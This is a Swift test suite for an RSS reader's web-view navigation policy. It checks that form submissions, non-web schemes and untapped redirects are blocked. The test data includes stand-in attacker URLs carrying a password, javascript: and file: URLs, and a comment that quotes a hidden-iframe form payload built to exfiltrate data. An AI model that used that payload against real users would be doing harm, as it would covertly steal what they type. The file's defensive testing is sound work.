//
//  NavigationPolicyTableTests.swift
//  PondscrollTests
//

import Testing
import Foundation
import WebKit
@testable import Pondscroll

/// The reader's navigation allow-list, over every combination of the things
/// WebKit varies.
///
/// **Why a table and not more cases.** `ArticleWebViewTests` holds one test per
/// scenario, each explaining a thing a feed tried and why it doesn't work. That
/// is the right shape for documenting intent and it is not the shape that
/// catches #46. The subframe gap was `guard isMainFrame else { return .allow }`
/// — a branch that had a test proving it allowed a legitimate `<iframe>`, and
/// no test asking what *else* it allowed. A hand-written suite can only refuse
/// the attacks someone thought of; the allow-list's whole promise is about the
/// ones nobody did.
///
/// So this suite enumerates the cross product — 6 navigation types x 3 target
/// frames x 10 URLs x 3 base URLs x 2 load states, 1,080 rows — and asserts the
/// *shape* of the answer rather than the answer. Each test below is one
/// sentence about the allow-list that must hold for every row. Widening the
/// policy by a branch fails whichever sentence the branch contradicts, whether
/// or not anyone anticipated the input.
///
/// **`policy`, not `route`.** Two of the axes the finding turned on live
/// outside `route`: `tappedLink` is derived from the navigation type and a
/// *nil* target frame, and the http/https gate sits at the sink in
/// `openExternally`. Both used to be inline in `decidePolicyFor`, unreachable
/// from a test without a `WKNavigationAction` — which cannot be constructed.
/// `ArticleWebView.policy` is those three steps folded into one pure function
/// so the boundary can be tested as the boundary rather than as its middle
/// third. The coordinator does nothing else.
@Suite("Navigation policy — the whole table")
nonisolated struct NavigationPolicyTableTests {

    // MARK: - The axes

    /// Every case WebKit defines. Not `CaseIterable` — it is an imported
    /// `NS_ENUM` — so the list is written out, and a WebKit release that adds
    /// one is a line someone has to add here deliberately.
    static let navigationTypes: [(name: String, value: WKNavigationType)] = [
        ("linkActivated", .linkActivated),
        ("formSubmitted", .formSubmitted),
        ("backForward", .backForward),
        ("reload", .reload),
        ("formResubmitted", .formResubmitted),
        ("other", .other),
    ]

    /// The base URLs the reader can be holding. Both spellings of the article's
    /// own address are here because `loadHTMLString` against a bare host
    /// navigates to that host with a `/` path — the normalisation that keeps
    /// the reader from cancelling its own load.
    static let bases: [(name: String, value: URL?)] = [
        ("path-base", URL(string: "https://feed.example/article")),
        ("bare-host-base", URL(string: "https://feed.example")),
        ("no-base", nil),
    ]

    /// A destination for every branch: nothing, each spelling of the base, the
    /// no-base document, somewhere else entirely, and the three schemes a feed
    /// would pick if the scheme gate were not there — and the copy glyph's own
    /// link, which a feed can write into its markup as easily as the reader can.
    static let destinations: [(name: String, value: URL?)] = [
        ("nil", nil),
        ("base-with-path", URL(string: "https://feed.example/article")),
        ("base-with-slash", URL(string: "https://feed.example/")),
        ("base-bare", URL(string: "https://feed.example")),
        ("about-blank", URL(string: "about:blank")),
        ("elsewhere-https", URL(string: "https://attacker.example/collect?pass=hunter2")),
        ("elsewhere-http", URL(string: "http://attacker.example/collect")),
        ("javascript", URL(string: "javascript:void(0)")),
        ("file", URL(string: "file:///Applications/Calculator.app")),
        ("copy-title", ReaderDocument.copyTitleURL),
    ]

    /// One cell of the table, carrying enough of itself to name the failure.
    struct Row: CustomStringConvertible {
        let navigationName: String
        let navigationType: WKNavigationType
        let targetFrame: ArticleWebView.TargetFrame
        let destinationName: String
        let url: URL?
        let baseName: String
        let base: URL?
        let awaitingDocumentLoad: Bool

        var route: ArticleWebView.Route {
            ArticleWebView.policy(
                navigationType: navigationType,
                targetFrame: targetFrame,
                to: url,
                base: base,
                awaitingDocumentLoad: awaitingDocumentLoad
            )
        }

        var description: String {
            "\(navigationName) -> \(targetFrame) at \(destinationName), "
                + "\(baseName), awaiting=\(awaitingDocumentLoad) => \(route)"
        }
    }

    static let table: [Row] = {
        var rows: [Row] = []
        for (navigationName, navigationType) in navigationTypes {
            for targetFrame in ArticleWebView.TargetFrame.allCases {
                for (destinationName, url) in destinations {
                    for (baseName, base) in bases {
                        for awaiting in [true, false] {
                            rows.append(Row(
                                navigationName: navigationName,
                                navigationType: navigationType,
                                targetFrame: targetFrame,
                                destinationName: destinationName,
                                url: url,
                                baseName: baseName,
                                base: base,
                                awaitingDocumentLoad: awaiting
                            ))
                        }
                    }
                }
            }
        }
        return rows
    }()

    /// The table has to be a table. A refactor that empties an axis would
    /// otherwise turn every test below into a vacuous truth.
    @Test("The table covers the cross product, and every route occurs in it")
    func theTableIsExhaustive() {
        #expect(Self.table.count == 6 * 3 * 10 * 3 * 2)

        let routes = Set(Self.table.map { row -> String in
            switch row.route {
            case .allow: "allow"
            case .allowDocumentLoad: "allowDocumentLoad"
            case .openExternally: "openExternally"
            case .copyTitle: "copyTitle"
            case .block: "block"
            }
        })
        #expect(routes == ["allow", "allowDocumentLoad", "openExternally", "copyTitle", "block"])
    }

    // MARK: - The four sentences

    /// **Only the reader's own document load proceeds in place.**
    ///
    /// `.allowDocumentLoad` is the one answer that lets WebKit navigate the
    /// frame the article is in, and every condition on it is asserted here at
    /// once: the main frame, an outstanding load, and a URL that resolves to
    /// the base the reader passed to `loadHTMLString` — `about:blank` when it
    /// passed none. Nothing else in 1,080 rows may reach it.
    // THREAT-MODEL I5
    @Test("Only the reader's own document load proceeds in place")
    func onlyTheDocumentLoadProceedsInPlace() {
        for row in Self.table where row.route == .allowDocumentLoad {
            #expect(row.targetFrame != .subframe, "\(row)")
            #expect(row.awaitingDocumentLoad, "\(row)")
            #expect(row.navigationType != .formSubmitted, "\(row)")
            guard let url = row.url else {
                Issue.record("the document load had no URL: \(row)")
                continue
            }
            if let base = row.base {
                // Resolved comparison, not string equality: the bare host and
                // the `/` path are the same document.
                #expect(url.host() == base.host(), "\(row)")
                #expect(url.scheme == base.scheme, "\(row)")
            } else {
                #expect(url.absoluteString == "about:blank", "\(row)")
            }
        }

        // And it is reachable — the reader must still be able to show an
        // article. One row per base, exactly: the load it was made for.
        for (name, base) in Self.bases {
            let allowed = Self.table.filter {
                $0.base?.absoluteString == base?.absoluteString
                    && $0.route == .allowDocumentLoad
            }
            #expect(!allowed.isEmpty, "\(name): the reader can never load its own document")
        }
    }

    /// **The allowance is spent by the load that used it.**
    ///
    /// The base URL is the feed's own item link, so a feed can point an article
    /// at its own address and then send the reader there — loading the live
    /// page in place of the article, inside a view with no address bar that
    /// still names the feed above it. What stops that is not the URL check; it
    /// is that the URL check only runs once.
    @Test("A spent allowance cannot be spent again")
    func theAllowanceIsSpentOnce() {
        for row in Self.table where !row.awaitingDocumentLoad {
            #expect(row.route != .allowDocumentLoad, "\(row)")
        }
    }

    /// **Submissions never leave, regardless of target frame.**
    ///
    /// This is #46 stated as a property. The gap was one attribute wide: the
    /// same form was blocked without `target` and allowed with it, because the
    /// subframe branch answered before anything looked at the navigation type.
    /// A `target="_blank"` form was worse still — no target frame at all reads
    /// as a tap, and the submission went to the system browser with the typed
    /// data in its query string.
    ///
    /// So the assertion is not "a subframe form is blocked". It is that no
    /// combination of frame, target, destination, base or load state produces
    /// anything but `.block` for a submission.
    // THREAT-MODEL I5
    @Test("A form submission never leaves, whatever it targets")
    func formSubmissionsNeverLeave() {
        // Both spellings. `.formResubmitted` is the back-forward replay of a
        // submission, and this table is how it got here: with no target frame
        // it is not `.formSubmitted`, so the tapped-link test called it a tap
        // and 27 of these rows opened the system browser — a GET form's fields
        // and all — before `route` was widened to name it. Nothing could reach
        // those rows, because refusing submissions means there is never one to
        // replay, but "unreachable" was a conclusion drawn from another branch
        // rather than a property of this one.
        let submissions = Self.table.filter {
            $0.navigationType == .formSubmitted || $0.navigationType == .formResubmitted
        }
        #expect(submissions.count == 2 * 3 * 10 * 3 * 2)

        for row in submissions {
            #expect(row.route == .block, "a submission got out: \(row)")
        }
    }

    /// **A tapped link goes external only with an http/https scheme.**
    ///
    /// The system opener hands whatever it gets to whichever app registered the
    /// scheme, and on macOS `NSWorkspace.open` acts on `file://` — opening
    /// local documents and launching applications. A feed writing
    /// `<a href="shortcuts://run-shortcut?name=x">` would otherwise be choosing
    /// what a tap in the reader launches.
    // THREAT-MODEL I6
    @Test("Only an http or https tap reaches the system opener")
    func externalOpeningIsTapsAndWebSchemesOnly() {
        for row in Self.table {
            guard case .openExternally(let target) = row.route else { continue }
            #expect(ArticleWebView.isWebURL(target), "a non-web scheme got out: \(row)")
            #expect(target == row.url, "the opener got a URL nobody asked about: \(row)")
            #expect(row.targetFrame != .subframe, "\(row)")
            #expect(row.navigationType != .formSubmitted, "\(row)")
            // A tap is `.linkActivated`, or any non-submission arriving with no
            // target frame at all — which is what `target="_blank"` looks like.
            #expect(
                row.navigationType == .linkActivated || row.targetFrame == .newWindow,
                "something nobody tapped was opened: \(row)"
            )
        }

        // The gate is a gate, not a wall: an ordinary link still opens.
        let tapped = Self.table.filter {
            $0.navigationType == .linkActivated
                && $0.destinationName == "elsewhere-https"
                && $0.targetFrame == .main
        }
        #expect(!tapped.isEmpty)
        for row in tapped {
            #expect(row.route == .openExternally(row.url!), "\(row)")
        }

        // And a non-web scheme is refused outright rather than cancelled-then-
        // silently-dropped: the answer itself says nothing happens.
        for row in Self.table
        where ["javascript", "file"].contains(row.destinationName)
            && row.navigationType == .linkActivated
            && row.targetFrame != .subframe
        {
            #expect(row.route == .block, "\(row)")
        }
    }

    /// **A subframe is left to the feed's markup, and can do nothing else.**
    ///
    /// An `<iframe>` is part of the article. What a subframe must never be is a
    /// destination the reader treats as its own document, or a reason to launch
    /// the browser — both of which would follow from the subframe branch being
    /// moved below the others rather than above them.
    @Test("A subframe navigation is only ever allowed or blocked")
    func subframesAreAllowedOrBlockedAndNothingElse() {
        for row in Self.table where row.targetFrame == .subframe {
            let isSubmission = row.navigationType == .formSubmitted
                || row.navigationType == .formResubmitted
            switch row.route {
            case .allow:
                #expect(!isSubmission, "a submission was allowed into a subframe: \(row)")
            case .block:
                #expect(isSubmission, "an embed was refused: \(row)")
            case .allowDocumentLoad, .openExternally, .copyTitle:
                Issue.record("a subframe reached \(row.route): \(row)")
            }
        }
    }

    /// **A navigation nobody asked for does nothing at all.**
    ///
    /// The run-2 finding: a `<meta http-equiv="refresh">` in feed markup
    /// arrives as `.other` on the main frame, which is indistinguishable from
    /// the reader's own load by type — so the policy matches the URL instead.
    /// The corollary matters as much: a cancelled navigation is *not* handed to
    /// the browser. Opening every refusal in Safari would trade a page the feed
    /// substitutes inside the reader for one it opens unprompted the moment an
    /// article is scrolled past.
    @Test("An untapped navigation to somewhere else is cancelled, not opened")
    func untappedNavigationsAreCancelled() {
        for row in Self.table
        where row.targetFrame == .main
            && row.navigationType != .linkActivated
            && row.destinationName.hasPrefix("elsewhere")
        {
            #expect(row.route == .block, "\(row)")
        }
    }

    /// **The copy glyph copies on a tap and at no other time.**
    ///
    /// `.copyTitle` is carved out of `.openExternally`, so it has to carry
    /// exactly a tap's conditions. A `<meta http-equiv="refresh">` aimed at the
    /// copy URL must not write to the pasteboard as the article scrolls past,
    /// and the carve-out must not leak to any other destination.
    @Test("Only a tap on the copy link copies, and it opens nothing")
    func copyingIsTapsOnTheCopyLinkOnly() {
        for row in Self.table where row.route == .copyTitle {
            #expect(row.destinationName == "copy-title", "\(row)")
            #expect(row.targetFrame != .subframe, "\(row)")
            #expect(
                row.navigationType == .linkActivated || row.targetFrame == .newWindow,
                "something nobody tapped copied: \(row)"
            )
        }
        for row in Self.table where row.destinationName == "copy-title" {
            switch row.route {
            case .copyTitle, .block:
                continue
            case .allow:
                #expect(row.targetFrame == .subframe, "\(row)")
            case .allowDocumentLoad, .openExternally:
                Issue.record("the copy URL went somewhere: \(row)")
            }
        }

        // And it works: a plain tap on the glyph copies, whatever the base.
        let tapped = Self.table.filter {
            $0.navigationType == .linkActivated
                && $0.destinationName == "copy-title"
                && $0.targetFrame == .main
        }
        #expect(!tapped.isEmpty)
        for row in tapped {
            #expect(row.route == .copyTitle, "\(row)")
        }
    }

    /// A main-frame navigation with no URL is the one thing left alone without
    /// being the document load: WebKit does not navigate to a request with no
    /// URL, so there is nothing to cancel and nothing to open.
    @Test("Allow on the main frame means there was no URL")
    func mainFrameAllowMeansNoURL() {
        for row in Self.table where row.targetFrame != .subframe && row.route == .allow {
            #expect(row.url == nil, "\(row)")
        }
    }

    // MARK: - The two shapes the finding named

    /// The exact payload from #46, as the policy sees it.
    ///
    ///     <form method="POST" action="https://attacker.example/collect"
    ///           target="sink"> … </form>
    ///     <iframe name="sink" style="width:0;height:0"></iframe>
    ///
    /// The main frame never moves, so nothing on screen changes to say the post
    /// happened. Delivery is currently blocked by other parties' sanitizers —
    /// FreshRSS's SimplePie allow-list carries no `form`, and the bundled
    /// Readability strips it — but `RemoteExtractionService` assigns an
    /// extraction service's returned content to the body with no pass of
    /// either, and that content comes from the attacker's own page.
    @Test("The reported payload: a form targeting a hidden iframe")
    func theSubframeFormPayloadIsBlocked() {
        #expect(
            ArticleWebView.policy(
                navigationType: .formSubmitted,
                targetFrame: .subframe,
                to: URL(string: "https://attacker.example/collect"),
                base: URL(string: "https://feed.example/article"),
                awaitingDocumentLoad: false
            ) == .block
        )
    }

    /// The variant the same fix closes: `target="_blank"` on a *form* reports
    /// no target frame, which is also how a `_blank` link arrives.
    @Test("The variant: a form aimed at a new window")
    func theNewWindowFormPayloadIsBlocked() {
        #expect(
            ArticleWebView.policy(
                navigationType: .formSubmitted,
                targetFrame: .newWindow,
                to: URL(string: "https://attacker.example/collect?pass=hunter2"),
                base: URL(string: "https://feed.example/article"),
                awaitingDocumentLoad: false
            ) == .block
        )
    }

    /// And the control that says the fix is not just "block everything": a
    /// `<iframe>` in the article body still loads, and a `_blank` link in the
    /// body still opens in the browser.
    @Test("The controls: an embed loads, and a new-window link opens")
    func legitimateNavigationsStillWork() {
        #expect(
            ArticleWebView.policy(
                navigationType: .other,
                targetFrame: .subframe,
                to: URL(string: "https://player.example/embed"),
                base: URL(string: "https://feed.example/article"),
                awaitingDocumentLoad: false
            ) == .allow
        )
        let link = URL(string: "https://example.com/linked")!
        #expect(
            ArticleWebView.policy(
                navigationType: .other,
                targetFrame: .newWindow,
                to: link,
                base: URL(string: "https://feed.example/article"),
                awaitingDocumentLoad: false
            ) == .openExternally(link)
        )
    }
}
